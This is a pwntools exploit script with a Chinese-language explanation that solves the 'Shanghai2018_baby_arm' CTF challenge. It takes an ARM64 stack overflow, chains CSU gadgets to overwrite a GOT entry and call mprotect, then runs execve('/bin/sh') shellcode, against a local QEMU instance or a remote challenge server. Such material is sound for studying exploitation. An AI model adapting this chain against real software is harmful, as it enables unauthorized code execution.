#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
================================================================================
漏洞分析: Shanghai2018_baby_arm (pwn)
================================================================================

【漏洞概述】
这是一个ARM64 (AArch64) 架构的栈溢出漏洞题目。程序允许用户输入Name，
然后进行某种操作。存在两次输入机会，第一次可以写入shellcode，
第二次触发栈溢出。

【漏洞类型】
1. 栈缓冲区溢出 - Name输入未检查长度
2. 任意地址写 - 通过CSU gadget实现
3. 代码执行 - mprotect使内存可执行后执行shellcode

【利用思路】
1. 第一次输入: 发送shellcode (execve("/bin/sh"))
2. 栈溢出覆盖返回地址
3. 利用CSU gadget调用read修改GOT表
4. 利用CSU gadget调用mprotect使内存可执行
5. 跳转到shellcode执行

【关键Gadgets】
- CSU gadget @ 0x4008CC  用于控制x0-x2参数和调用任意函数
- mprotect PLT           修改内存权限

【CSU Gadget原理】
ARM64的__libc_csu_init函数提供了通用的gadget:
```
0x4008CC: ldr x3, [x21, x19*8]
         add x3, x3, x20
         blr x3          ; 调用目标函数

0x4008AC: ldr x0, [x22, x23*8]  ; x0 = 参数1
         ldr x1, [x24, x25*8]    ; x1 = 参数2
         ldr x2, [x26, x27*8]    ; x2 = 参数3
         ...
```

通过控制x19-x27寄存器，可以:
1. 调用任意函数 (x19, x20, x21控制)
2. 传递任意参数 (x22-x27控制)

【调试方法】
- 本地调试: python solve.py l
- QEMU调试: python solve.py d
- QEMU模拟: qemu-aarch64 -L /usr/aarch64-linux-gnu ./pwn

================================================================================
"""

from pwn import *
import sys

# 设置二进制上下文
context.binary = "./pwn"
context.log_level = "debug"

# 连接方式选择
if sys.argv[1] == "l":
    # 本地QEMU用户态模拟
    io = process(["qemu-aarch64", "-L", "/usr/aarch64-linux-gnu", "./pwn"])
elif sys.argv[1] == "d":
    # 调试模式
    io = process(["qemu-aarch64", "-g", "1234", "-L", "/usr/aarch64-linux-gnu", "./pwn"])
else:
    # 远程连接
    io = remote("106.75.126.171", 33865)

def csu_rop(call, x0, x1, x2):
    """
    构造CSU gadget ROP链

    参数:
        call: 要调用的函数地址 (GOT表项)
        x0: 第一个参数
        x1: 第二个参数
        x2: 第三个参数

    原理:
        CSU gadget布局:
        0x4008CC: 设置调用目标
        0x4008AC: 设置参数x0, x1, x2

        需要构造的栈布局:
        [0x4008CC] [padding] [0x4008AC] [x19] [x20] [call]
        [x2] [x1] [x0] [padding]
    """
    payload = flat(
        0x4008CC,       # CSU gadget入口
        b'00000000',    # padding
        0x4008ac,       # 参数设置gadget
        0, 1,           # x19, x20
        call,           # x21 -> 要调用的函数
        x2, x1, x0,     # x27, x25, x23 -> 参数
        b'22222222'     # padding
    )
    return payload

if __name__ == "__main__":
    elf = ELF("./pwn", checksec=False)

    # ========================================
    # Stage 1: 注入shellcode
    # ========================================
    #
    # 第一次输入Name时，将shellcode写入程序
    # shellcode位置: 栈上某个位置
    # 使用padding对齐确保shellcode地址可预测

    # ARM64 execve("/bin/sh") shellcode
    sc = asm(shellcraft.execve("/bin/sh"))

    # 使用nop padding对齐
    padding = asm('mov x0, x0')  # ARM64 nop

    # 发送shellcode
    # padding * 0x10 确保对齐
    io.sendafter("Name:", padding * 0x10 + sc)
    sleep(0.01)

    # ========================================
    # Stage 2: 栈溢出 + 修改GOT
    # ========================================
    #
    # 利用栈溢出调用read修改GOT表
    # 将mprotect地址写入某个GOT表项

    # 计算偏移
    # cyclic(72) 填充到返回地址

    # 构造ROP链:
    # 1. 调用read(0, elf.got['__gmon_start__'], 8)
    #    从stdin读取8字节写入GOT表
    # 2. 我们将发送mprotect的PLT地址

    payload = flat(
        cyclic(72),     # padding到返回地址
        csu_rop(
            elf.got['read'],              # 调用read
            0,                             # x0 = stdin fd
            elf.got['__gmon_start__'],    # x1 = 目标地址(GOT)
            8                              # x2 = 读取字节数
        ),
        0x400824        # 返回地址 (继续执行)
    )

    io.send(payload)
    sleep(0.01)

    # 发送mprotect PLT地址，覆盖GOT表项
    io.send(flat(elf.plt['mprotect']))
    sleep(0.01)

    # ========================================
    # Stage 3: 再次注入shellcode
    # ========================================
    #
    # 重新发送shellcode确保在正确位置

    io.sendafter("Name:", padding * 0x10 + sc)
    sleep(0.01)

    # ========================================
    # Stage 4: 调用mprotect使栈可执行
    # ========================================
    #
    # mprotect(addr, len, prot)
    # addr: 0x411000 (栈区域地址，需要页对齐)
    # len: 0x1000 (一页)
    # prot: 7 (RWX)

    payload = flat(
        cyclic(72),     # padding
        csu_rop(
            elf.got['__gmon_start__'],    # 调用mprotect (已写入GOT)
            0x411000,                      # x0 = 栈地址
            0x1000,                        # x1 = 大小
            7                              # x2 = RWX权限
        ),
        0x411068        # 跳转到shellcode地址
    )

    sleep(0.01)
    io.send(payload)

    # ========================================
    # Stage 5: 获取shell
    # ========================================

    io.interactive()
